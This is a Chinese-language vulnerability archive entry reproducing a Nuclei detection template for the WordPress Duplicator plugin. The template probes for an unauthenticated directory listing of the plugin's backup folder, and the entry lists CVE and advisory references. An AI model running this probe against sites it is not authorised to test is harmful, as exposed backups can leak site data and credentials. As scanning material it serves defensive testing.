---
title: 'unauthenticated-duplicator-disclosure: WordPress Duplicator Plugin - Information disclosure'
cve: ''
severity: 中危
type: ''
vendor: snapcreek
product: WordPress Duplicator Plugin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/unauthenticated-duplicator-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/iecFdNodfaM0W0wvrVYeWFLjzNaQqJ_LhlQBo6KWSvzZ2qxF8kZ3pFWXnDl36tDnk-oF1y7Ke5BBO4GaJMIK6Ptn5_aoRVwy2XLmTTGePSHEuJ0PfN9nqonSSDx6ZRXT0A
references:
- https://wpscan.com/vulnerability/6b540712-fda5-4be6-ae4b-bd30a9d9d698/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/duplicator/duplicator-1241-sensitive-information-disclosure-leading-to-remote-code-execution
- https://nvd.nist.gov/vuln/detail/CVE-2020-11738
- https://www.exploit-db.com/exploits/51874
- https://patchstack.com/database/wordpress/plugin/duplicator/vulnerability/wordpress-duplicator-plugin-1-5-9-full-path-disclosure-vulnerability
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/duplicator/duplicator-159-full-path-disclosure
- https://nvd.nist.gov/vuln/detail/CVE-2022-2551
- https://github.com/advisories/GHSA-2xxp-777x-hr57
- https://wpscan.com/vulnerability/f27d753e-861a-4d8d-9b9a-6c99a8a7ebe0
- https://www.exploit-db.com/exploits/50993
- https://wpscan.com/vulnerability/7026d0be-9e57-4ef4-84a2-f7122e36c0cd
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-duplicator-plugin-147-information-disclosure-vulnerability_12507
---

# unauthenticated-duplicator-disclosure: WordPress Duplicator Plugin - Information disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/iecFdNodfaM0W0wvrVYeWFLjzNaQqJ_LhlQBo6KWSvzZ2qxF8kZ3pFWXnDl36tDnk-oF1y7Ke5BBO4GaJMIK6Ptn5_aoRVwy2XLmTTGePSHEuJ0PfN9nqonSSDx6ZRXT0A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress Duplicator Plugin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Unauthenticated Information disclosure of Duplicator WordPress plugin sensitive files.

## PoC

```yaml
id: unauthenticated-duplicator-disclosure

info:
  name: WordPress Duplicator Plugin - Information disclosure
  author: tess
  severity: medium
  description: |
    Unauthenticated Information disclosure of Duplicator WordPress plugin sensitive files.
  metadata:
    verified: true
    max-request: 2
  tags: wordpress,wp,wp-plugin,misconfig,disclosure,unauth,exposure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/backups-dup-lite/tmp/"
      - "{{BaseURL}}/wp-content/backups-dup-lite"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'Index of /wp-content/backups-dup-lite/'

      - type: word
        part: header
        words:
          - 'text/html'

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100a86e3ea149abc0e2d519b72c1d59dea4410f58b714f3cc312c393eb893f66b6f022100d47823637278ad0240067946bfc5b38d10f4b2b24619cffb0b522ec9958be419:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_unauthenticated-duplicator-disclosure-wordpress-duplicator-plugin-information-disclosure.yaml`](../../pocs/2025/2025_unauthenticated-duplicator-disclosure-wordpress-duplicator-plugin-information-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/unauthenticated-duplicator-disclosure.yaml
- https://wpscan.com/vulnerability/6b540712-fda5-4be6-ae4b-bd30a9d9d698/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/duplicator/duplicator-1241-sensitive-information-disclosure-leading-to-remote-code-execution
- https://nvd.nist.gov/vuln/detail/CVE-2020-11738
- https://www.exploit-db.com/exploits/51874
- https://patchstack.com/database/wordpress/plugin/duplicator/vulnerability/wordpress-duplicator-plugin-1-5-9-full-path-disclosure-vulnerability
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/duplicator/duplicator-159-full-path-disclosure
- https://nvd.nist.gov/vuln/detail/CVE-2022-2551
- https://github.com/advisories/GHSA-2xxp-777x-hr57
- https://wpscan.com/vulnerability/f27d753e-861a-4d8d-9b9a-6c99a8a7ebe0
- https://www.exploit-db.com/exploits/50993
- https://wpscan.com/vulnerability/7026d0be-9e57-4ef4-84a2-f7122e36c0cd
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-duplicator-plugin-147-information-disclosure-vulnerability_12507
